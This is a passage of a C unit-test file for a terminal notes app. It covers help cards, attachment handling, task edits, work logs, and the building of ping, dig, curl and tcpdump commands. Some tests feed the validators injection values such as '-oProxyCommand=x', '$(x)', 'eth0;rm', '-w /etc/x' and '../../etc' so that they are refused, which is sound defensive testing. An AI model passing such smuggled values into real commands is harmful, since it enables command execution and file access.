    f = fopen(path, "w");
    if (f) {
        fputs("lesson 999 step -3 done zz\n", f);
        fclose(f);
    }
    tutorial_load(&q);
    CHECK(q.lesson == 0 && q.step == 0, "progress: a bad file is the start");
    tutorial_forget();
    CHECK(stat(path, &st) != 0, "tutorial_forget");

    for (const char *const *m = TUTORIAL_MADE; *m; m++) {
        snprintf(path, sizeof path, "%s/%s", vault, *m);
        unlink(path);
    }
    if (keep)
        setenv("XDG_STATE_HOME", keep, 1);
    else
        unsetenv("XDG_STATE_HOME");
    free(keep);
    free(vp);
    char cmd[800];
    snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
    CHECK(system(cmd) == 0, "clean up");
}

static const ImportHost *ih(const ImportSet *s, const char *name)
{
    for (size_t i = 0; i < s->len; i++)
        if (!strcmp(s->items[i].name, name))
            return &s->items[i];
    return NULL;
}

static const char *ikv(const ImportHost *h, const char *k)
{
    for (size_t i = 0; h && i < h->keys.len; i++)
        if (!strcmp(h->keys.items[i], k))
            return h->vals.items[i];
    return "";
}

/* The inventory: import, choosing hosts, status, backups, diff. */
/* The preview text and map for a note's text, as links_expand makes them
 * for a note with no embeds: one pair per line. */
static void mdt_input(const char *t, Buf *d, IdxVec *m)
{
    memset(d, 0, sizeof *d);
    memset(m, 0, sizeof *m);
    buf_add(d, "", 0);
    for (const char *p = t; ; ) {
        iv_push(m, (size_t)(p - t));
        iv_push(m, d->len);
        const char *e = strchr(p, '\n');
        if (!e) {
            buf_adds(d, p);
            break;
        }
        buf_add(d, p, (size_t)(e - p + 1));
        p = e + 1;
    }
}

/* Every laid-out line within the width; the map ascending both ways. */
static int mdt_sane(const Buf *d, const IdxVec *m, int width)
{
    for (const char *p = d->s; *p; ) {
        const char *e = strchr(p, '\n');
        size_t n = e ? (size_t)(e - p) : strlen(p);
        if ((*p == MDT_ROW || *p == MDT_HEAD) && mdt_cells(p + 1, n - 1) > width)
            return 0;
        if (!e)
            break;
        p = e + 1;
    }
    for (size_t k = 2; k + 1 < m->len; k += 2)
        if (m->items[k] <= m->items[k - 2] || m->items[k + 1] <= m->items[k - 1])
            return 0;
    for (size_t k = 1; k < m->len; k += 2)
        if (m->items[k] > d->len)
            return 0;
    return 1;
}

/* the task list's edits: due dates typed, a line rewritten or removed, a new one placed */
/* The help cards (help.h): dates in examples, finding a card, filtering,
 * and putting an example into a note. */
static void test_help(void)
{
    struct tm tm = { .tm_year = 126, .tm_mon = 11, .tm_mday = 31, .tm_hour = 12, .tm_isdst = -1 };
    time_t now = mktime(&tm);                   /* 2026-12-31 */
    char *x = help_expand("due {%date%}, {%date+1%}, {%date-31%}; {%time%} {%date", now);
    CHECK(!strcmp(x, "due 2026-12-31, 2027-01-01, 2026-11-30; {%time%} {%date"), "expand: %s", x);
    free(x);
    x = help_expand("{%date+99999999999999999999%} {%date+12345%} {%date+%} {%date+9999%}", now);
    CHECK(!strcmp(x, "{%date+99999999999999999999%} {%date+12345%} {%date+%} 2054-05-17"),
          "too far, or no number: as written: %s", x);
    free(x);
    x = help_expand("{{date}} stays", now);
    CHECK(!strcmp(x, "{{date}} stays"), "a template's placeholder is not ours: %s", x);
    free(x);

    CHECK(HELP_NCARDS >= 14, "cards: %d", HELP_NCARDS);
    int tasks = help_find("tasks");
    CHECK(tasks >= 0 && !strcmp(HELP_CARDS[tasks].title, "Tasks"), "find tasks");
    CHECK(help_find("TASKS") == tasks && help_find("todo") == tasks, "any case, other names");
    int rep = help_find("repeat");
    CHECK(rep >= 0 && !strncmp(HELP_CARDS[rep].title, "Repeats", 7), "repeat");
    CHECK(help_find("reminders") == rep, "a word of the title");
    CHECK(help_find("commands") >= 0 && help_find(":") < 0 && help_find("") < 0 &&
          help_find("zzz") < 0 && help_find(NULL) < 0, "commands; nothing for :, '', zzz");
    CHECK(help_find("ssh") == help_find("sessions"), "ssh: Sessions and SSH");
    for (int i = 0; i < HELP_NCARDS; i++) {
        const HelpCard *c = &HELP_CARDS[i];
        CHECK(help_find(c->title) == i, "each found by its title: %s", c->title);
        CHECK(help_count(c, "") > 0 && c->n > 0 && c->intro[0] && !strncmp(c->guide, "Guide/", 6),
              "%s: examples, an introduction, a chapter", c->title);
        for (int k = 0; k < c->n; k++)
            CHECK(c->ex[k].kind == HX_GROUP || (c->ex[k].what[0] && c->ex[k].text[0]),
                  "%s: example %d has text", c->title, k);
    }
    const HelpCard *t = &HELP_CARDS[tasks];
    int milk = -1;
    for (int k = 0; k < t->n; k++)
        if (strstr(t->ex[k].text, "Buy milk"))
            milk = k;
    CHECK(milk >= 0 && help_matches(t, milk, "buy MILK") && !help_matches(t, milk, "ssh") &&
          help_matches(t, milk, "tasks"), "matches: its text, any case; the card's title");
    CHECK(help_count(t, "zzzz") == 0, "no match");
    Buf p = {0};
    buf_add(&p, "", 0);
    help_plain("`a` lists `x`", &p);
    CHECK(!strcmp(p.s, "a lists x"), "plain: %s", p.s);
    buf_free(&p);

    struct {
        const char *note, *ex, *want;
        size_t first, last;
        const char *why;
    } in[] = {
        { "", "- [ ] a", "- [ ] a\n", 1, 1, "" },
        { "# T\n- [ ] x\n", "- [ ] a", "# T\n- [ ] x\n- [ ] a\n", 3, 3, "" },
        { "# T\n- [ ] x", "- [ ] a", "# T\n- [ ] x\n- [ ] a\n", 3, 3, "" },
        { "# T\n1. one\n", "- [ ] a", "# T\n1. one\n- [ ] a\n", 3, 3, "" },
        { "# T\nwords\n", "- [ ] a", "# T\nwords\n\n- [ ] a\n", 4, 4, "" },
        { "# T\n- [ ] x\n", "[[A]]", "# T\n- [ ] x\n\n[[A]]\n", 4, 4, "" },
        { "# T\n\n", "a\nb", "# T\n\na\nb\n", 3, 4, "" },
        { "# T\n", "---\nk: v\n---", "---\nk: v\n---\n# T\n", 1, 3, "" },
        { "", "---\nk: v\n---", "---\nk: v\n---\n", 1, 3, "" },
        { "---\na: 1\n---\n# T\n", "---\nk: v\nl:\n  - x\n---",
          "---\na: 1\nk: v\nl:\n  - x\n---\n# T\n", 3, 5, "" },
        { "---\nk: 1\n---\n# T\n", "---\nk: v\nm: w\n---", "---\nk: 1\nm: w\n---\n# T\n", 3, 3,
          "kept its own k" },
        { "---\nK: 1\n---\n", "---\nk: v\n---", "---\nK: 1\nk: v\n---\n", 3, 3, "" },
        { "---\nk: 1\nm: 2\n---\n", "---\nk: v\nm: w\n---", NULL, 0, 0, "it has k, m already" },
        { "---\nk: 1\n", "---\nm: w\n---", NULL, 0, 0, "no closing ---" },
        { "x", "", NULL, 0, 0, "nothing to put in" },
        { "# T\n![[a.png]]\n", "![[b.png]]", "# T\n![[a.png]]\n![[b.png]]\n", 3, 3, "" },
        { "# T\nsee [[A]] too\n", "![[b.png]]", "# T\nsee [[A]] too\n\n![[b.png]]\n", 4, 4, "" },
    };
    for (size_t k = 0; k < sizeof in / sizeof in[0]; k++) {
        size_t f = 0, l = 0;
        char why[200];
        char *got = help_insert(in[k].note, in[k].ex, &f, &l, why, sizeof why);
        CHECK(in[k].want ? got && !strcmp(got, in[k].want) && f == in[k].first && l == in[k].last
                         : got == NULL,
              "insert %zu: %s (lines %zu-%zu)", k, got ? got : "(none)", f, l);
        CHECK(in[k].why[0] ? strstr(why, in[k].why) != NULL : !why[0], "insert %zu: why '%s'",
              k, why);
        free(got);
    }
}

/* Attachments (attach.h): where they go, a picture's kind and size, names,
 * copying in, links, pasted names, base64. */
static int have_all(const char *p) { (void)p; return 1; }
static int have_none(const char *p) { (void)p; return 0; }
static int have_host(const char *p) { return !strcmp(p, "host") || !strcmp(p, "traceroute"); }

static void test_nettools(void)
{
    CHECK(nettool_kind("ping") == NT_PING && nettool_kind("http") == NT_HTTP &&
          nettool_kind("nope") < 0 && nettool_kind(NULL) < 0, "nettool kinds");
    Buf w = {0};
    nettool_word(&w, "web01.example.com");
    nettool_word(&w, " ");
    nettool_word(&w, "a b'c");
    CHECK(w.s && !strcmp(w.s, "web01.example.com' ''a b'\\''c'"), "nettool_word: %s", w.s);
    buf_free(&w);
    CHECK(nettool_target_ok("10.0.0.5") && nettool_target_ok("[fe80::1]") &&
          !nettool_target_ok("-oProxyCommand=x") && !nettool_target_ok("a b") &&
          !nettool_target_ok(""), "nettool targets");
    struct { int kind; const char *words; int (*have)(const char *); const char *want; } c[] = {
        { NT_PING, "web01", have_all, "ping -c 4 web01" },
        { NT_PING, "web01 x", have_all, NULL },
        { NT_PING, "-f", have_all, NULL },
        { NT_TRACE, "8.8.8.8", have_all, "mtr -r -n -c 5 8.8.8.8" },
        { NT_TRACE, "8.8.8.8", have_host, "traceroute -n 8.8.8.8" },
        { NT_TRACE, "8.8.8.8", have_none, NULL },
        { NT_DNS, "example.com MX @1.1.1.1", have_all, "dig +noall +answer +stats example.com MX @1.1.1.1" },
        { NT_DNS, "example.com @1.1.1.1 AAAA", have_all, "dig +noall +answer +stats example.com AAAA @1.1.1.1" },
        { NT_DNS, "example.com MX", have_host, "host -t MX example.com" },
        { NT_DNS, "example.com $(x)", have_all, NULL },
        { NT_DNS, "example.com", have_none, NULL },
        { NT_PORT, "web01 22 443", have_all, "/x/cnotes net port web01 22 443" },
        { NT_PORT, "web01", have_all, NULL },
        { NT_PORT, "web01 70000", have_all, NULL },
        { NT_PORT, "web01 2a", have_all, NULL },
        { NT_HTTP, "example.com", have_none, NULL },
        { NT_HTTP, "http://a/b?c=1&d=2", have_all, NULL },  /* (checked below: quoted) */
    };
    for (size_t k = 0; k < sizeof c / sizeof c[0]; k++) {
        StrVec words = {0}, out = {0};
        char *copy = xstrdup(c[k].words);
        for (char *t = strtok(copy, " "); t; t = strtok(NULL, " "))
            sv_push(&words, xstrdup(t));
        free(copy);
        char err[300] = "";
        int rc = nettool_lines(c[k].kind, &words, "/x/cnotes", c[k].have, &out, err, sizeof err);
        if (k == sizeof c / sizeof c[0] - 1)
            CHECK(rc == 0 && out.len == 1 && strstr(out.items[0], "curl -sS ") &&
                  strstr(out.items[0], " 'http://a/b?c=1&d=2'"), "http: the address quoted: %s",
                  out.len ? out.items[0] : err);
        else if (c[k].want)
            CHECK(rc == 0 && out.len == 1 && !strcmp(out.items[0], c[k].want),
                  "net %s [%s]: %s", nettool_name(c[k].kind), c[k].words, out.len ? out.items[0] : err);
        else
            CHECK(rc != 0 && err[0] && !out.len, "net %s [%s] refused: %s",
                  nettool_name(c[k].kind), c[k].words, err);
        sv_free(&words);
        sv_free(&out);
    }
    char said[300];
    CHECK(nettool_port("no-such-host.invalid", 80, 500, said, sizeof said) == 3, "port: no host: %s",
          said);

    StrVec a = {0};
    char err[300];
    CHECK(capture_args("", "port 53", 50, &a, err, sizeof err) == 0 && a.len == 10 &&
          !strcmp(a.items[2], "any") && !strcmp(a.items[6], "-") && !strcmp(a.items[8], "50") &&
          !strcmp(a.items[9], "port 53"), "capture args");
    sv_free(&a);
    CHECK(capture_args("eth0;rm", "", 0, &a, err, sizeof err) != 0 && !a.len, "capture: bad iface");
    CHECK(capture_args("-w", "", 0, &a, err, sizeof err) != 0, "capture: iface not an option");
    CHECK(capture_args("eth0", "-w /etc/x", 0, &a, err, sizeof err) != 0, "capture: filter not an option");
    CHECK(capture_args("eth0", "port 53\nx", 0, &a, err, sizeof err) != 0, "capture: one-line filter");
    CHECK(capture_args("eth0", "", 0, &a, err, sizeof err) == 0 && a.len == 7, "capture: no count");
    sv_free(&a);

    const char *lines =
        "23:59:58.100000 IP 10.0.0.5.51514 > 93.184.216.34.443: Flags [S], seq 1, length 0\n"
        "23:59:58.200000 IP 93.184.216.34.443 > 10.0.0.5.51514: Flags [S.], seq 2, length 0\n"
        "23:59:59.000000 eth0  Out IP 10.0.0.5.40000 > 10.0.0.1.53: 1234+ A? example.com. (29)\n"
        "23:59:59.100000 eth0  In  IP 10.0.0.1.53 > 10.0.0.5.40000: 1234 1/0/0 A 1.2.3.4 (45)\n"
        "    0x0000:  4500 0054\n"
        "00:00:01.000000 ARP, Request who-has 10.0.0.1 tell 10.0.0.5, length 28\n"
        "00:00:01.500000 IP 10.0.0.5 > 10.0.0.1: ICMP echo request, id 1, seq 1, length 64\n"
        "00:00:02.000000 IP6 fe80::1.546 > ff02::1:2.547: dhcp6 solicit\n"
        "00:00:02.100000 IP 10.0.0.2 > 224.0.0.5: OSPFv2, Hello, length 44\n"
        "00:00:03.000000 IP 10.0.0.5.51514 > 93.184.216.34.443: Flags [.], ack 1, length 0\n";
    Buf sum = {0}, head = {0};
    long np = 0;
    capture_summary(lines, 2, &sum, &head, &np);
    CHECK(np == 9, "summary: 9 packets (not the hex line): %ld", np);
    CHECK(sum.s && strstr(sum.s, "- 9 packets over 5 s (23:59:58 to 00:00:03)"), "summary: past midnight: %s", sum.s);
    CHECK(sum.s && strstr(sum.s, "Kinds: HTTPS 3 · DNS 2 · ARP 1 · DHCPv6 1 · ICMP 1 · OSPFv2 1"),
          "summary: kinds: %s", sum.s);
    CHECK(sum.s && strstr(sum.s, "  - 10.0.0.5 ↔ 93.184.216.34:443 (HTTPS): 3\n") &&
          strstr(sum.s, "  - 10.0.0.5 ↔ 10.0.0.1:53 (DNS): 2\n") &&
          strstr(sum.s, "fe80::1 ↔ [ff02::1:2]:547 (DHCPv6): 1"), "summary: conversations: %s", sum.s);
    CHECK(head.s && !strncmp(head.s, "23:59:58.100000", 15) && strchr(head.s, 0x0a) && strchr(strchr(head.s, 0x0a) + 1, 0x0a) && !strchr(strchr(strchr(head.s, 0x0a) + 1, 0x0a) + 1, 0x0a),
          "summary: the first lines");
    buf_free(&sum);
    buf_free(&head);
    capture_summary("", 5, &sum, &head, &np);
    CHECK(np == 0 && sum.s && !strcmp(sum.s, "- no packets\n") && !head.len, "summary: none");
    buf_free(&sum);
    buf_free(&head);
    char name[200];
    capture_name(0, "web 01/x", name, sizeof name);
    CHECK(!strncmp(name, "Capture 19", 10) && strstr(name, " web-01-x.pcap"), "capture name: %s", name);
    CHECK(capture_is_file("a/b.PCAP") && capture_is_file("x.pcapng") && !capture_is_file("x.png") &&
          !capture_is_file("pcap"), "capture files");
}

static void test_attach(void)
{
    Settings st;
    memset(&st, 0, sizeof st);
    char f[256];
    struct { const char *set; int obs; const char *note, *want; } fo[] = {
        { "", 0, "projects/Plan", "attachments" }, { "", 1, "projects/Plan", "" },
        { "/", 0, "a/b/Plan", "" }, { "./", 0, "a/b/Plan", "a/b" }, { "./", 0, "Plan", "" },
        { "./img", 0, "a/Plan", "a/img" }, { "./img", 0, "Plan", "img" },
        { "files/pics/", 0, "a/Plan", "files/pics" }, { "/files", 1, "Plan", "files" },
        { "///x//y/./", 0, "Plan", "x/y" }, { "../../etc", 0, "Plan", "attachments" },
        { "./../..", 0, "a/Plan", "attachments" }, { "a/../b", 0, "Plan", "attachments" },
    };
    for (size_t k = 0; k < sizeof fo / sizeof fo[0]; k++) {
        snprintf(st.attachment_folder, sizeof st.attachment_folder, "%s", fo[k].set);
        st.obsidian = fo[k].obs;
        attach_folder(&st, fo[k].note, f, sizeof f);
        CHECK(!strcmp(f, fo[k].want), "folder '%s' for %s: '%s'", fo[k].set, fo[k].note, f);
    }

    char kind[16];
    int w, h;
    const unsigned char pngh[] = "\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\x05\0\0\0\x02\xd0\x08\x02";
    CHECK(attach_image_mem(pngh, sizeof pngh, kind, sizeof kind, &w, &h) == 1 &&
          !strcmp(kind, "PNG") && w == 1280 && h == 720, "png %s %dx%d", kind, w, h);
    const unsigned char gif[] = "GIF89a\x40\x01\xf0\x00";
    CHECK(attach_image_mem(gif, 10, kind, sizeof kind, &w, &h) == 1 && w == 320 && h == 240,
          "gif %dx%d", w, h);
    const unsigned char jpg[] = "\xff\xd8\xff\xe0\x00\x04xx\xff\xc0\x00\x11\x08\x01\xe0\x02\x80\x03xxxx";
    CHECK(attach_image_mem(jpg, sizeof jpg - 1, kind, sizeof kind, &w, &h) == 1 &&
          !strcmp(kind, "JPEG") && w == 640 && h == 480, "jpeg %dx%d", w, h);
    unsigned char webp[40] = "RIFF\0\0\0\0WEBPVP8X\x0a\0\0\0\0\0\0\0";
    webp[24] = 0x7f; webp[25] = 0x02; webp[27] = 0xdf; webp[28] = 0x01;   /* 640x480 */
    CHECK(attach_image_mem(webp, sizeof webp, kind, sizeof kind, &w, &h) == 1 &&
          !strcmp(kind, "WebP") && w == 640 && h == 480, "webp %dx%d", w, h);
    unsigned char bmp[30] = "BM";
    bmp[18] = 100; bmp[22] = 0x9c; bmp[23] = 0xff; bmp[24] = 0xff; bmp[25] = 0xff;  /* -100 */
    CHECK(attach_image_mem(bmp, sizeof bmp, kind, sizeof kind, &w, &h) == 1 && w == 100 &&
          h == 100, "bmp %dx%d", w, h);
    const char *svg = "\xef\xbb\xbf <?xml version=\"1.0\"?>\n<svg width=\"10\">";
    CHECK(attach_image_mem((const unsigned char *)svg, strlen(svg), kind, sizeof kind, &w, &h) == 1
          && !strcmp(kind, "SVG") && w == 0, "svg");
    CHECK(attach_image_mem((const unsigned char *)"hello", 5, kind, sizeof kind, &w, &h) == 0 &&
          attach_image_mem(pngh, 10, kind, sizeof kind, &w, &h) == 0, "not pictures");
    const unsigned char cut[] = "\xff\xd8\xff\xe0\xff\xff";
    CHECK(attach_image_mem(cut, 6, kind, sizeof kind, &w, &h) == 1 && w == 0, "a cut JPEG");

    CHECK(attach_is_embedded("a/b.PNG") && attach_is_embedded("x.pdf") &&
          !attach_is_embedded("x.zip") && !attach_is_embedded("noext"), "embedded kinds");
    char nm[64];
    attach_clean_name("/tmp/a#b[c]|d^e\\f.png", nm, sizeof nm);
    CHECK(!strcmp(nm, "a-b-c--d-e-f.png"), "clean: %s", nm);
    attach_clean_name("...", nm, sizeof nm);
    CHECK(!strcmp(nm, "attachment"), "clean dots: %s", nm);
    attach_clean_name(".hidden. ", nm, sizeof nm);
    CHECK(!strcmp(nm, "hidden"), "clean ends: %s", nm);

    struct tm tm = { .tm_year = 126, .tm_mon = 11, .tm_mday = 17, .tm_hour = 14, .tm_min = 30,
                     .tm_sec = 12, .tm_isdst = -1 };
    attach_paste_name(mktime(&tm), "png", nm, sizeof nm);
    CHECK(!strcmp(nm, "Pasted image 20261217143012.png"), "paste name %s", nm);

    Buf b = {0};
    CHECK(attach_base64("aGVs\nbG8=", &b) == 0 && b.len == 5 && !memcmp(b.s, "hello", 5),
          "base64");
    buf_free(&b);
    CHECK(attach_base64("aGV*", &b) == -1, "base64 refuses junk");
    buf_free(&b);
    CHECK(attach_base64("aGVs=bG8", &b) == -1, "base64: nothing after =");
    buf_free(&b);

    char dir[] = "/tmp/cnotes-attach-XXXXXX", out[] = "/tmp/cnotes-attach-out-XXXXXX";
    if (!mkdtemp(dir) || !mkdtemp(out)) {
        CHECK(0, "mkdtemp");
        return;
    }
    write_note(dir, "Plan", "# Plan\n");
    char src[600], src2[600], other[600];
    snprintf(src, sizeof src, "%s/shot.png", out);
    snprintf(src2, sizeof src2, "%s/my shot (1).png", out);
    snprintf(other, sizeof other, "%s/sub", out);
    FILE *fp = fopen(src, "wb");
    if (fp) { fwrite(pngh, 1, sizeof pngh, fp); fclose(fp); }
    fp = fopen(src2, "wb");
    if (fp) { fputs("different", fp); fclose(fp); }
    mkdir(other, 0700);
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "attach vault");
    char rel[600], err[300] = "";
    int copied = 0;
    CHECK(attach_put(&v, "attachments", src, src, NULL, 0, 1, rel, sizeof rel, &copied, err,
                     sizeof err) == 0 && copied && !strcmp(rel, "attachments/shot.png"),
          "dry run: %s %s", rel, err);
    char p[700];
    snprintf(p, sizeof p, "%s/attachments", dir);
    struct stat sb;
    CHECK(stat(p, &sb) != 0, "dry run writes nothing");
    CHECK(attach_put(&v, "attachments", src, src, NULL, 0, 0, rel, sizeof rel, &copied, err,
                     sizeof err) == 0 && copied && !strcmp(rel, "attachments/shot.png"),
          "copied: %s %s", rel, err);
    CHECK(attach_put(&v, "attachments", src, src, NULL, 0, 0, rel, sizeof rel, &copied, err,
                     sizeof err) == 0 && !copied && !strcmp(rel, "attachments/shot.png"),
          "the same file again: not copied (%s)", rel);
    CHECK(attach_put(&v, "attachments", "shot.png", NULL, "other", 5, 0, rel, sizeof rel,
                     &copied, err, sizeof err) == 0 && copied &&
          !strcmp(rel, "attachments/shot 1.png"), "a taken name gets a number: %s", rel);
    CHECK(attach_put(&v, "", src2, src2, NULL, 0, 0, rel, sizeof rel, &copied, err,
                     sizeof err) == 0 && !strcmp(rel, "my shot (1).png"), "at the top: %s", rel);
    snprintf(p, sizeof p, "%s/attachments/shot.png", dir);
    CHECK(attach_put(&v, "elsewhere", p, p, NULL, 0, 0, rel, sizeof rel, &copied, err,
                     sizeof err) == 0 && !copied && !strcmp(rel, "attachments/shot.png"),
          "a file in the vault: linked where it is (%s)", rel);
    CHECK(attach_put(&v, "x", other, other, NULL, 0, 0, rel, sizeof rel, &copied, err,
                     sizeof err) == -1 && strstr(err, "not a file"), "a folder: %s", err);
    char link[700], outside[700];
    snprintf(link, sizeof link, "%s/out", dir);
    snprintf(outside, sizeof outside, "%s", out);
    CHECK(symlink(outside, link) == 0 &&
          attach_put(&v, "out", src, src, NULL, 0, 0, rel, sizeof rel, &copied, err,
                     sizeof err) == -1 && strstr(err, "not a folder inside the vault"),
          "a folder that is a link out of the vault: refused (%s)", err);
    CHECK(attach_put(&v, "x", "/nonexistent/zz.png", "/nonexistent/zz.png", NULL, 0, 0, rel,
                     sizeof rel, &copied, err, sizeof err) == -1, "missing: %s", err);
    vault_free(&v);
    CHECK(vault_load(&v, dir) == 0, "attach vault again");
    Buf l = {0};
    attach_link(&v, "Plan", "attachments/shot.png", 0, &l);
    CHECK(!strcmp(l.s, "![[shot.png]]"), "link %s", l.s);
    l.len = 0;
    attach_link(&v, "Plan", "attachments/shot 1.png", 0, &l);
    CHECK(!strcmp(l.s, "![[shot 1.png]]"), "link %s", l.s);
    l.len = 0;
    attach_link(&v, "a/Plan", "attachments/shot 1.png", 1, &l);
    CHECK(!strcmp(l.s, "![](../attachments/shot%201.png)"), "markdown link %s", l.s);
    l.len = 0;
    attach_link(&v, "attachments/Plan", "attachments/x.zip", 1, &l);
    CHECK(!strcmp(l.s, "[x](x.zip)"), "markdown, beside it, not shown: %s", l.s);
    l.len = 0;
    attach_link(&v, "Plan", "my shot (1).png", 1, &l);
    CHECK(!strcmp(l.s, "![](<my shot (1).png>)"), "markdown with ( ): %s", l.s);
    l.len = 0;
    attach_link(&v, "Plan", "docs/report.zip", 0, &l);
    CHECK(!strcmp(l.s, "[[report.zip]]"), "not shown: %s", l.s);
    buf_free(&l);
    vault_free(&v);

    StrVec got = {0};
    char text[2000];
    snprintf(text, sizeof text, "%s\n", src);
    CHECK(attach_pasted_paths(text, &got) == 1 && got.len == 1, "a path");
    sv_free(&got);
    snprintf(text, sizeof text, "'%s' '%s'", src, src2);
    CHECK(attach_pasted_paths(text, &got) == 1 && got.len == 2, "two quoted");
    sv_free(&got);
    snprintf(text, sizeof text, "file://%s", src2);
    for (char *q = strstr(text, "my shot"); q && *q; q++)
        if (*q == ' ') {
            memmove(q + 3, q + 1, strlen(q + 1) + 1);
            memcpy(q, "%20", 3);
        }
    CHECK(attach_pasted_paths(text, &got) == 1 && got.len == 1 && strstr(got.items[0], "my shot"),
          "a file:// URI: %s", text);
    sv_free(&got);
    snprintf(text, sizeof text, "%s/my\\ shot\\ (1).png", out);
    CHECK(attach_pasted_paths(text, &got) == 1, "\\-escaped spaces: %s", text);
    sv_free(&got);
    snprintf(text, sizeof text, "%s\n/no/such/file.png", src);
    CHECK(attach_pasted_paths(text, &got) == 0 && got.len == 0, "one missing: none");
    CHECK(attach_pasted_paths("just some words", &got) == 0, "words");
    CHECK(attach_pasted_paths("https://example.com/a.png", &got) == 0, "a web address");
    CHECK(attach_pasted_paths(" \n\n", &got) == 0, "nothing");
    CHECK(attach_pasted_paths(other, &got) == 0, "a folder is not a file");
    snprintf(text, sizeof text, "'%s' words", src);
    CHECK(attach_pasted_paths(text, &got) == 0, "quoted, then not");
    sv_free(&got);
}

static void test_task_edits(void)
{
    int today = 20261216;                       /* a Wednesday */
    struct { const char *in; int want; } due[] = {
        { "", 0 }, { "none", 0 }, { " today ", 20261216 }, { "Tomorrow", 20261217 },
        { "+3", 20261219 }, { "+20", 20270105 }, { "fri", 20261218 }, { "wednesday", 20261223 },
        { "2027-02-28", 20270228 }, { "12-24", 20261224 }, { "01-02", 20270102 },
        { "2026-02-30", -1 }, { "soon", -1 }, { "+", -1 }, { "13-01", -1 },
    };
    for (size_t k = 0; k < sizeof due / sizeof due[0]; k++)
        CHECK(tasks_parse_due(due[k].in, today) == due[k].want, "due '%s': %d", due[k].in,
              tasks_parse_due(due[k].in, today));
    Buf l = {0};
    tasks_new_line(&l, "Order toner", 20261217);
    CHECK(!strcmp(l.s, "- [ ] Order toner [due:: 2026-12-17]"), "new line (%s)", l.s);
    l.len = 0;
    tasks_new_line(&l, "Call Ann", 0);
    CHECK(!strcmp(l.s, "- [ ] Call Ann"), "new line, no date (%s)", l.s);
    buf_free(&l);

    /* where a new task goes */
    struct { const char *in, *want; } add[] = {
        { "# D\n\n## Tasks\n- [ ]\n\nCreated 15:47\n", "# D\n\n## Tasks\n- [ ] X\n\nCreated 15:47\n" },
        { "## Tasks\n- [ ] a\n- [x] b\n\nnotes\n## Log\n", "## Tasks\n- [ ] a\n- [x] b\n- [ ] X\n\nnotes\n## Log\n" },
        { "## Tasks\nnothing yet\n", "## Tasks\n- [ ] X\nnothing yet\n" },
        { "# D\n", "# D\n\n## Tasks\n- [ ] X\n" },
        { "## Tasks\n```\n- [ ]\n```\n", "## Tasks\n- [ ] X\n```\n- [ ]\n```\n" },
    };
    for (size_t k = 0; k < sizeof add / sizeof add[0]; k++) {
        char *o = wl_add_item(add[k].in, "Tasks", "- [ ] X");
        CHECK(!strcmp(o, add[k].want), "add case %zu:\n%s", k, o);
        free(o);
    }

    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    write_note(dir, "T", "# T\n  * [ ] Renew \xF0\x9F\x93\x85 2026-12-20 [remind:: 09:00] \xF0\x9F\x94\x81 every year\n"
                         "- [ ] Plain [due:: 2026-12-18]\n- [ ] Gone\nend\n");
    Vault v;
    vault_load(&v, dir);
    TaskVec tv = {0};
    tasks_collect(&v, "", 0, &tv);
    CHECK(tv.len == 3, "three tasks (%zu)", tv.len);
    char err[300] = "";
    const Task *renew = NULL, *plain = NULL, *gone = NULL;
    for (size_t i = 0; i < tv.len; i++) {
        const char *t = tv.items[i].text;
        if (!strcmp(t, "Renew"))
            renew = &tv.items[i];
        else if (!strcmp(t, "Plain"))
            plain = &tv.items[i];
        else if (!strcmp(t, "Gone"))
            gone = &tv.items[i];
    }
    CHECK(renew && plain && gone, "the three found");
    if (renew && plain && gone) {
        CHECK(tasks_edit(&v, renew, "Renew the domain", 20261221, err, sizeof err) == 0, "edit (%s)", err);
        char *t = slurp(dir, "T");
        CHECK(t && strstr(t, "  * [ ] Renew the domain \xF0\x9F\x93\x85 2026-12-21 [remind:: 09:00] "
                             "\xF0\x9F\x94\x81 every year\n"), "edit keeps the indent, marker, styles, reminder:\n%s", t);
        CHECK(tasks_edit(&v, plain, "Plain", 0, err, sizeof err) != 0 && strstr(err, "changed since"),
              "a stale view is refused (%s)", err);
        free(t);
        tasks_free(&tv);
        vault_free(&v);
        vault_load(&v, dir);
        tasks_collect(&v, "", 0, &tv);
        for (size_t i = 0; i < tv.len; i++) {
            if (!strcmp(tv.items[i].text, "Plain"))
                CHECK(tasks_edit(&v, &tv.items[i], "Plain", 0, err, sizeof err) == 0, "no date (%s)", err);
        }
        tasks_free(&tv);
        vault_free(&v);
        vault_load(&v, dir);
        tasks_collect(&v, "", 0, &tv);
        for (size_t i = 0; i < tv.len; i++)
            if (!strcmp(tv.items[i].text, "Gone"))
                CHECK(tasks_delete(&v, &tv.items[i], err, sizeof err) == 0, "delete (%s)", err);
        t = slurp(dir, "T");
        CHECK(t && strstr(t, "\n- [ ] Plain\nend\n") && !strstr(t, "Gone"),
              "the date cleared, the line deleted:\n%s", t);
        free(t);
    }
    tasks_free(&tv);
    vault_free(&v);
    char p[512];
    snprintf(p, sizeof p, "%s/T.md", dir);
    unlink(p);
    rmdir(dir);
}

static void test_worklog(void)
{
    CHECK(wl_ticket_id_ok("4521") && wl_ticket_id_ok("INC0012345") && wl_ticket_id_ok("a.b_c-1") &&
          !wl_ticket_id_ok("") && !wl_ticket_id_ok("../x") && !wl_ticket_id_ok("-x") &&
          !wl_ticket_id_ok(".x") && !wl_ticket_id_ok("a b") && !wl_ticket_id_ok("a\"b"),
          "ticket ids");
    CHECK(wl_duration("20m") == 20 && wl_duration("1h") == 60 && wl_duration("1h30m") == 90 &&
          wl_duration("90") == 90 && wl_duration("1.5h") == 90 && wl_duration("1 h 30 min") == 90 &&
          wl_duration("20 min") == 20 && wl_duration("") < 0 && wl_duration("x") < 0 &&
          wl_duration("0") < 0 && wl_duration("-5m") < 0 && wl_duration("1h30") < 0 &&
          wl_duration("99999999h") < 0, "durations");
    char d[40];
    wl_duration_str(20, d, sizeof d);
    CHECK(!strcmp(d, "20 min"), "%s", d);
    wl_duration_str(90, d, sizeof d);
    CHECK(!strcmp(d, "1 h 30 min"), "%s", d);
    wl_duration_str(120, d, sizeof d);
    CHECK(!strcmp(d, "2 h"), "%s", d);

    char *t = wl_add_line("# Day\n\nNotes.\n", "- 09:00 a");
    CHECK(!strcmp(t, "# Day\n\nNotes.\n\n## Log\n- 09:00 a\n"), "a Log section made: %s", t);
    char *t2 = wl_add_line(t, "- 09:30 b");
